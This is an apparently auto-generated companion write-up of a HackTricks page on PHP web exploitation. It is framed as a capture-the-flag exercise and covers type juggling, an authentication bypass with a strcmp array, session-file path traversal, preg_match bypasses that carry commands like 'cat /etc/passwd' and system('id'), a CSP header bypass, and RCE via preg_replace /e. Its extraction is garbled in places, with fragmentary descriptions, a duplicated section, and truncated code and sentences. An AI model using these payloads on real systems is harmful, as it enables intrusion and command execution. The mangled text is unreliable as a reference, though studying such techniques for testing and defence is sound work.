# PHP Tricks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BFDD2131AA9DC8EE`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/php-tricks-esp/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

This is also valid for phpMyAdmin cookies. Cookies: Locations:

## Concept

Look if you can insert code in calls to these functions (from here): If yo are debugging a PHP application you can globally enable error printing in/etc/php5/apache2/php.ini adding display_errors = On and restart apache : sudo systemctl restart apache2

## Objective

Reproduce the documented solution for PHP Tricks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Cookies common location:
- in\_array()
- strcmp()/strcasecmp()
- Strict type Juggling

## Tools

curl, python, strings, file

## Phases

### analysis: Cookies common location:

This is also valid for phpMyAdmin cookies. Cookies: Locations:

```bash
/var/lib/php/sessions
/var/lib/php5/
/tmp/
Example: ../../../../../../tmp/sess_d1d531db62523df80e1153ada1d4b02e
```

**Expected:** PHPSESSID
phpMyAdmin

### analysis: **in\_array()**

Type Juggling also affects to the in_array() function by default (you need to set to true the third argument to make an strict comparison):

```php
$values = array("apple","orange","pear","grape");
var_dump(in_array(0, $values));
//True
var_dump(in_array(0, $values, true));
//False
```

### analysis: strcmp()/strcasecmp()

If this function is used for any authentication check (like checking the password) and the user controls one side of the comparison, he can send an empty array instead of a string as the value of the password (https://example.com/login.php/?username=admin&password[]=) and bypass this check: The same error occurs with strcasecmp()

```php
if (!strcmp("real_pwd","real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
if (!strcmp(array(),"real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; }
// Real Password
```

### analysis: Strict type Juggling

Even if === is being used there could be errors that makes the comparison vulnerable to type juggling. For example, if the comparison is converting the data to a different type of object before comparing:

```php
(int) "1abc" === (int) "1xyz" //This will be true
```

### exploitation: New line bypass

However, when delimiting the start of the regexppreg_match() only checks the first line of the user input, then if somehow you can send the input in several lines, you could be able to bypass this check. Example: To bypass this check you could send the value with new-lines urlencoded (%0A) or if you can send JSON data, send it in several lines: Find an example here: https://ramadistra.dev/fbctf-2019-rceservice

```php
$myinput="aaaaaaa
11111111"; //Notice the new line
echo preg_match("/1/",$myinput);
//1  --> In this scenario preg_match find the char "1"
echo preg_match("/1.*$/",$myinput);
//1  --> In this scenario preg_match find the char "1"
echo preg_match("/^.*1/",$myinput);
//0  --> In this scenario preg_match DOESN'T find the char "1"
echo preg_match("/^.*1.*$/",$myinput);
//0  --> In this scenario preg_match DOESN'T find the char "1"
```

### exploitation: New line bypass (command 2)

However, when delimiting the start of the regexppreg_match() only checks the first line of the user input, then if somehow you can send the input in several lines, you could be able to bypass this check. Example: To bypass this check you could send the value with new-lines urlencoded (%0A) or if you can send JSON data, send it in several lines: Find an example here: https://ramadistra.dev/fbctf-2019-rceservice

```php
{
  "cmd": "cat /etc/passwd"
}
```

### exploitation: **Length error bypass**

(This bypass was tried apparently on PHP 5.2.5 and I couldn't make it work on PHP 7.3.15)\ If you can send to preg_match() a valid very large input, it won't be able to process it and you will be able to bypass the check. For example, if it is blacklisting a JSON you could send: From: https://medium.com/bugbountywriteup/solving-each-and-every-fb-ctf-challenge-part-1-4bce03e2ecb0

```bash
payload = '{"cmd": "ls -la", "injected": "'+ "a"*1000001 + '"}'
```

### exploitation: ReDoS Bypass

Trick from: https://simones-organization-4.gitbook.io/hackbook-of-a-hacker/ctf-writeups/intigriti-challenges/1223 and https://mizu.re/post/pong In short the problem happens because the preg_* functions in PHP builds upon the PCRE library. In PCRE certain regular expressions are matched by using a lot of recursive calls, which uses up a lot of stack space. It is possible to set a limit on the amount of recursions allowed, but in PHP this limit defaults to 100.000 which is more than fits in the st

```python
payload = f"@dimariasimone on{'X'*500_001} {{system('id')}}"
```

**Expected:** return false thus making the application think that our input is not malicious, throwing the surprise at the end of the payload something like {system()} to get SSTI --> RCE --> flag :).

### analysis: Execute After Redirect (EAR)

If PHP is redirecting to another page but no die or exit function is called after the header Location is set, the PHP continues executing and appending the data to the body:

### analysis: password\_hash/password\_verify

This functions are typically used in PHP to generate hashes from passwords and to to check if a password is correct compared with a hash.\ The supported algorithms are: PASSWORD_DEFAULT and PASSWORD_BCRYPT (starts with $2y$). Note that PASSWORD\_DEFAULT is frequently the same as PASSWORD\_BCRYPT. And currently, PASSWORD\_BCRYPT has a size limitation in the input of 72bytes. Therefore, when you try to hash something larger than 72bytes with this algorithm only the first 72B will be used:

```php
$cont=71; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
False

$cont=72; echo password_verify(str_repeat("a",$cont), password_hash(str_repeat("a",$cont)."b", PASSW
True
```

### analysis: Causing error after setting headers

From this twitter thread you can see that sending more than 1000 GET params or 1000 POST params or 20 files, PHOP is not going to be setting headers in the response. Allowing to bypass for example CSP headers being set in codes like:

```php
<?php
header("Content-Security-Policy: default-src 'none';");
if (isset($_GET["xss"])) echo $_GET["xss"];
```

### exploitation: **RCE via** **preg\_replace()**

To execute the code in the "replace" argument is needed at least one match.\ This option of preg\_replace has been deprecated as of PHP 5.5.0.

```php
preg_replace(pattern,replace,base)
preg_replace("/a/e","phpinfo()","whatever")
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/php-tricks-esp/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
